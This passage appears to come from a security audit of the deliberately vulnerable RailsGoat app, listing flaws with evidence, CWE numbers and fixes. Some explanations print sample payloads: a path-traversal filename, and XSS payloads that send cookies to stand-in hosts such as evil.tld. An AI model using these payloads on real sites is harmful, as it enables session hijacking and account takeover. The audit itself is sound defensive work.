- **Explanation**: The attacker-supplied `original_filename` is concatenated into the destination path with no sanitization (`File.basename`) or prefix check. Uploading a file named `../../../../config/initializers/evil.rb` (or `../../config/master.key`, `../Gemfile`, `../../app/views/...`) writes attacker-controlled bytes anywhere the process user can write, i.e. the whole application tree. This allows overwriting source/config to achieve remote code execution, planting a persistent web shell or modifying `public/` assets for stored XSS, and destroying the application. Fix: derive the name with `File.basename(file.original_filename)`, enforce an extension/whitelist, resolve the final path and verify it stays inside `public/data` (`File.realpath(...).start_with?(data_path)`).

## app/models/user.rb

### [HIGH] Unsalted MD5 used for password hashing
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327
- **Evidence**:
```ruby
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as a single, **unsalted** MD5 digest (`hash_password`), and authentication compares digests directly (`user.password == Digest::MD5.hexdigest(password)`, line 45). MD5 is a fast, collision-broken hash with no key schedule or work factor, and because there is no per-user salt, identical passwords produce identical digests. Any attacker who obtains a database dump (SQL injection, backup leak, insider access) can recover the plaintext passwords for the entire user base in seconds with rainbow tables / hashcat on a GPU, and identical hashes immediately reveal which users share a password. The `==` comparison is also not constant time. Use `has_secure_password`/bcrypt or Argon2id instead.

### [HIGH] Authentication token derived deterministically from user ID (predictable session token)
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```ruby
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end

      self.save!
    end
```
- **Explanation**: The `auth_token` — the credential used to authenticate API/session requests — is not random at all: it is a deterministic function of the user's sequential primary key (`self.id`). The only "entropy" preventing collisions is the uniqueness check in the loop. Consequently: (a) if `Encryption.encrypt_sensitive_value` is deterministic (fixed IV / ECB / plain encryption) or the app key is ever leaked or brute-forced, an attacker can compute valid tokens for *any* user ID offline and hijack every account; (b) the token space is trivially enumerable for anyone who can guess the encryption scheme, and knowing a victim's user ID (from `/users/1`, ordering of listings, etc.) is enough. Tokens also never expire and are not rotated on password change or logout, so a leaked token is valid forever. Generate with `SecureRandom.urlsafe_base64(32)` and store only a hash of the token server-side.

### [MEDIUM] User enumeration through distinct authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```ruby
    def self.authenticate(email, password)
      auth = nil
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: `authenticate` raises `"#{email} doesn't exist!"` for unknown accounts and `"Incorrect Password!"` for wrong passwords. Any attacker submitting candidate e-mail addresses through the login/password-reset endpoint can distinguish valid registered users from non-existent ones, which enables targeted phishing, credential stuffing prioritization, and confirmation of account existence (e.g., employee e-mail formats). Additionally the caller-supplied e-mail is interpolated verbatim into an exception message; if that message is rendered in an error page or API response without escaping it becomes a reflected XSS vector. Always raise a single generic "Invalid email or password" error and look up the user in constant time with a dummy digest comparison.

### [MEDIUM] Password strength/confirmation rules enforced only on create
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-521
- **Evidence**:
```ruby
  validates :password, presence: true,
                       confirmation: true,
                       length: {within: 6..40},
                       on: :create,
                       if: :password
```
- **Explanation**: All password constraints are scoped `on: :create`, and even then `if: :password` skips them whenever the attribute is blank/nil at create time. On any `update` (profile edit, self-service password change, or an account-takeover via a mass-assignment-enabled update endpoint) the `password` attribute bypasses validation entirely, so an attacker — or a user — can set a 1-character, empty-string, or whitespace-only password and authenticate with it. Note also that the max length of 40 combined with MD5 truncates the effective secret. Enforce `presence`/`length` on `:create` and `:update` and validate the password before hashing.

### [MEDIUM] Sensitive PII (SSN) stored unencrypted because encryption hook is disabled
- **File**: `app/models/user.rb:31`
- **CWE**: CWE-312
- **Evidence**:
```ruby
    # Uncomment below line to use encrypted SSN(s)
    #work_info.build_key_management(:iv => SecureRandom.hex(32))
```
- **Explanation**: The only code path that provisions the key-management/encryption record for a new user's `work_info` (SSN) is commented out, so records are created without an IV/encryption key and the SSN is persisted in cleartext in the database. Anyone with read access to the DB (SQL injection, backup/log leakage, a reporting/analytics role) recovers every employee's SSN, enabling full identity theft. Sensitive identifiers should be encrypted (or tokenized) by default rather than behind a commented-out opt-in; also note `SecureRandom.hex(32)` yields 64 hex characters, not a valid 16-byte AES IV, so the intended construction is itself broken.

## app/models/work_info.rb

### [HIGH] Cleartext storage of SSN (encryption callback disabled)
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
  #before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` callback that would move the SSN out of the plaintext column and into `encrypted_ssn` is commented out. As a result every record is persisted with `self.SSN` populated and `encrypted_ssn` nil. Any read access to the database (SQL injection elsewhere, a leaked read replica/backup, a `to_json`/serializer dump, DBA or ops access, log of INSERT statements) yields full Social Security numbers rather than ciphertext. Additionally `decrypt_ssn` would be called on a nil `encrypted_ssn` in `last_four`, which raises an unhandled `OpenSSL` error rather than failing safely.

### [HIGH] Unauthenticated AES-256-CBC encryption (no integrity protection) of SSN
- **File**: `app/models/work_info.rb:39`
- **CWE**: CWE-353
- **Evidence**:
```
    def cipher_type
      "aes-256-cbc"
    end
```
- **Explanation**: The SSN is protected with raw CBC and no MAC (no encrypt-then-MAC / no AEAD such as AES-GCM). CBC ciphertext is bit-flippable: anyone able to write to the column (second-order SQLi, a compromised admin tool, an import endpoint) can modify ciphertext blocks to predictably alter the decrypted SSN/derived data. Because `decrypt_ssn` performs `aes.final` and any padding error propagates to the caller, an attacker who can observe whether decryption succeeds (500 vs. 200, or error message differences) can mount a classic padding-oracle attack to decrypt stored SSNs byte-by-byte without the key. Use an AEAD mode with a per-record random nonce and store the tag, verifying it before decryption.

### [MEDIUM] Static, reused IV derived from stored key material (CBC IV reuse)
- **File**: `app/models/work_info.rb:16`
- **CWE**: CWE-329
- **Evidence**:
```
      aes.key = key[0..31]
      aes.iv = iv if iv != nil
      self.encrypted_ssn = aes.update(self.SSN) + aes.final
      self.SSN = nil
```
- **Explanation**: The IV is not generated per encryption; it is read from the persistent `key_management` association (`def iv ... self.key_management.iv`) and is therefore a single fixed value reused for the same user across every `encrypt_ssn`/`decrypt_ssn` call and combined with the same global `KEY`. Reusing (key, IV) pairs with CBC produces deterministic ciphertexts, so two users with the same IV/derived keystream or the same user re-encrypting records will yield identical or prefix-comparable ciphertext for equal SSNs (SSNs share well-known prefixes such as area numbers), enabling pattern analysis and block-wise recovery of plaintext via known-plaintext/ciphertext munging. A fresh random IV must be generated for each encryption and stored alongside the ciphertext.

### [LOW] Encryption key material taken from an application-wide global constant
- **File**: `app/models/work_info.rb:29`
- **CWE**: CWE-321
- **Evidence**:
```
    def key
      raise "Key Missing" unless KEY.present?
      KEY
    end
```
- **Explanation**: All users' SSN confidentiality depends on a single application-wide constant `KEY` (and only `key[0..31]`, the first 32 characters, is used as the AES-256 key). There is no per-record/per-user data key and no key derivation (KDF) or rotation, so compromise of one environment variable/source file exposes every encrypted SSN in the system, and truncating the key by character offset silently weakens it (e.g. a hex-encoded key gives only 128 bits of real entropy while appearing to be 256-bit). If `KEY` is checked into source or into a committed credentials file it becomes a hardcoded secret. Keys should come from a secrets manager/KMS, be full-length validated, and ideally be wrapped per-tenant/per-user data keys.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored Cross-Site Scripting via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
                  <!--
                  VULNERABILITY: XSS via html_safe
                  I'm going to use HTML safe because we had some weird stuff
                  going on with funny chars and jquery, plus it says safe so I'm guessing
                  nothing bad will happen
                  -->
                  <span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is attacker-controllable user input (set during signup or updated through account settings) and is rendered without escaping because `.html_safe` explicitly marks the raw string as trusted HTML, disabling Rails' automatic output encoding. An attacker registers (or edits their profile) with a payload such as `<img src=x onerror=fetch('//evil.tld/?c='+document.cookie)>` or `<script>...</script>`; the payload is stored in the database and then executed in the browser of **every** user who loads any page rendering this shared header — including administrators. Because this is a layout partial, the injected script runs in an authenticated context, letting the attacker steal session cookies, perform authenticated state-changing requests (CSRF-free), deface the UI, or keylog subsequent input, resulting in full account takeover. The fix is to remove `.html_safe` and let ERB escape the value (`<%= current_user.first_name %>`).

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via unvalidated URL fragment in `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
  <script>
    // support for multiple languages coming soon!
    try {
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
      }
    } catch(err) {
      // Silently fail
    }
  </script>
```
- **Explanation**: The login page reads the URL fragment (`location.hash`) with client-side JavaScript, URL-decodes it and concatenates it verbatim into a `document.write()` call. The fragment is fully attacker-controlled and is never encoded or validated. An attacker crafts a link such as:

  `https://target/sessions#msg=<img src=x onerror="fetch('https://evil/'+document.cookie)">`

  When a victim (an unauthenticated user, administrator, or anyone who clicks the link while on the login page) visits it, the decoded value is injected into the live DOM. Because the string is written with `document.write` during page parsing, injected `<script>` elements and event-handler attributes execute in the origin of the login page. This yields full script execution: session/CSRF-token theft, credential harvesting via a forged login form, forced state-changing POST requests, or defacement/phishing of the trusted login page. The failure of `split("#")[1]` logic does not mitigate this — `#msg=<payload>` still reaches the sink (and a payload containing no `=` such as `#<img src=x onerror=alert(1)>` is likewise decoded and written).

  Fix: never write attacker-influenced data into the DOM this way. Use `textContent` (e.g. `el.textContent = paramValue`), an allowlist of message values, or render server-side with proper escaping (`<%= ... %>` / `html_escape`).

## config/initializers/constants.rb

### [HIGH] Hardcoded token salt secret in source control
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) — see also CWE-321
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive/verify access tokens is a constant string committed into the repository. Anyone with read access to the codebase (developers, CI logs, a leaked repo, or a public GitHub mirror) obtains the exact value used by the application. With the salt known, an attacker can precompute digests/HMAC inputs for candidate tokens or forged user identifiers, drastically reducing the brute-force work factor for token forgery and enabling offline cracking of any leaked token digest. It also means all deployments/environments share one secret, so rotation requires a code change and a full release, and the compromise of one environment compromises every other. This value must be loaded from an environment variable / secrets manager and rotated.

### [HIGH] Static, hardcoded initialization vector (IV)
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329 (Generation of Predictable IV with CBC Mode) — see also CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```ruby
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A single, fixed initialization vector is baked into the source and presumably reused for every encryption operation. With a constant IV in CBC (or any chaining mode), identical plaintext prefixes always produce identical ciphertext blocks, which leaks structure and lets an attacker detect/relate records (e.g., recognizing the same user id or session payload across tokens). It also enables byte-flipping / chosen-ciphertext manipulation and, combined with the exposed salt above, makes offline verification of guessed plaintexts feasible. If this value is also reused with different keys across environments, cross-environment decryption becomes possible. IVs must be cryptographically random and unique per encryption (`SecureRandom.random_bytes(16)`) and prepended to the ciphertext, never stored as a constant.

## config/initializers/key.rb

### [HIGH] Hard-coded Cryptographic Key in Source Control
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
   1  # frozen_string_literal: true
   2  # NOTE:
   3  # RailsGoat intentionally uses an insecure approach for key management.
   4  # This is done to demonstrate bad practices for educational purposes.
   5  #
   6  # In real-world Rails applications:
   7  # - Rails 5.1 supports encrypted secrets via config/secrets.yml
   8  # - Rails 5.2+ supports encrypted credentials via credentials.yml.enc
   9  # - Secrets are commonly provided via environment variables (ENV)
  10  #
  11  # Hardcoding keys or omitting secure secret management must NEVER be done
  12  # in production applications.
  13  if Rails.env.production?
  14    # Specify env variable/location/etc. to retrieve key from
  15  else
  16    KEY = "123456789101112123456789101112123456789101112"
  17  end
```
- **Explanation**: A cryptographic key is committed directly into the application source as a global Ruby constant (`KEY`). Anyone with read access to the repository (developers, CI systems, forks, leaked source, GitHub scraping bots) recovers the exact same secret used by every deployment. An attacker can therefore:
  - Forge or validate any value protected with this key — e.g. HMAC signatures, signed tokens, encrypted payloads, password/password-reset tokens, or CSRF-like values derived from `KEY` — bypassing integrity and authenticity guarantees.
  - Decrypt or tamper with data that was encrypted under `KEY`, since the key never changes between installs and cannot be rotated without a code release.
  
  Additionally, the `production?` branch is empty, so the "secure" path never assigns `KEY` at all — meaning any environment misclassification (or running in production with `Rails.env` not correctly set, e.g. missing `RAILS_ENV`) silently falls back to the public, hard-coded key rather than failing safely. Fix by loading the key from an external secret store / environment variable (`ENV['APP_KEY']`), failing loudly when it is absent, and rotating the exposed value.

## config/initializers/session_store.rb

### [HIGH] Session Cookie Flagged as Readable by JavaScript (`httponly: false`)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The `_railsgoat_session` cookie is explicitly emitted with `httponly: false`, so `document.cookie` can read it from any script executing in the application's origin. Any XSS vulnerability (reflected, stored, or DOM-based) anywhere in the app becomes a full account/session takeover: the attacker injects a small script that exfiltrates the session cookie to an external host, then replays it to impersonate the victim — including an authenticated admin, since the session cookie grants the server-side identity. Disabling HttpOnly also lets malicious third-party/embedded scripts and browser extensions harvest session tokens. The flag should be `httponly: true` (Rails' default) so the cookie is only sent by the browser in HTTP requests and is never reachable from JavaScript.

### [MEDIUM] Session Cookie Configured Without the `Secure` Attribute
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-614
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The store options only set `key` and `httponly`; `secure: true` (and `expire_after`) are omitted, so the session cookie is transmitted over plain HTTP as well as HTTPS. An attacker positioned on the network (malicious Wi‑Fi, ARP spoofing, HTTP downgrade/stripping, or any mixed-content request) can sniff the `_railsgoat_session` value in cleartext request headers and immediately hijack the user's authenticated session. Setting `secure: true` ensures the browser only sends the cookie over TLS-protected connections.

## openshift-configs/Dockerfile

### [HIGH] Use of End-of-Life, Vulnerable Base Image (ruby:2.6.5)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (released Dec 2019) is an end-of-life release of an end-of-life Ruby branch; the underlying Debian image is likewise unpatched. Any CVE published after this release (interpreter memory-corruption, `WEBrick`/`Net::HTTP`/`OpenSSL`-backed TLS issues, ReDoS in bundled stdlib, plus unpatched Debian/`libpq`/`nodejs` packages pulled in at line 2) applies to every container built from this image and cannot be fixed without a rebuild. An attacker who gains any code-execution or input-injection foothold in the app can rely on these known, publicly documented exploits to escape the application layer. The tag is also mutable (not pinned by digest), so the exact base image content is uncontrolled. Pin to a supported Ruby release (e.g. `ruby:3.x-slim`) by digest and rebuild regularly.

### [LOW] Whole Build Context Copied Into Image Layer (`ADD . /myapp`)
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: This copies the entire build context into an image layer, including anything present in the repository/working directory that is not excluded (there is no `.dockerignore` referenced and none is created). Local development artifacts such as `.git` history, `.env`/`database.yml` credentials, TLS keys, or Rails `master.key`/credential files are baked into an immutable image layer that anyone able to pull the image can extract with `docker save`/layer inspection — even if a later line deletes them. Restrict the copy to the application source (explicit `COPY` of `Gemfile`, `app/`, `config/`, etc.) and enforce a `.dockerignore` so secrets never enter the build context.
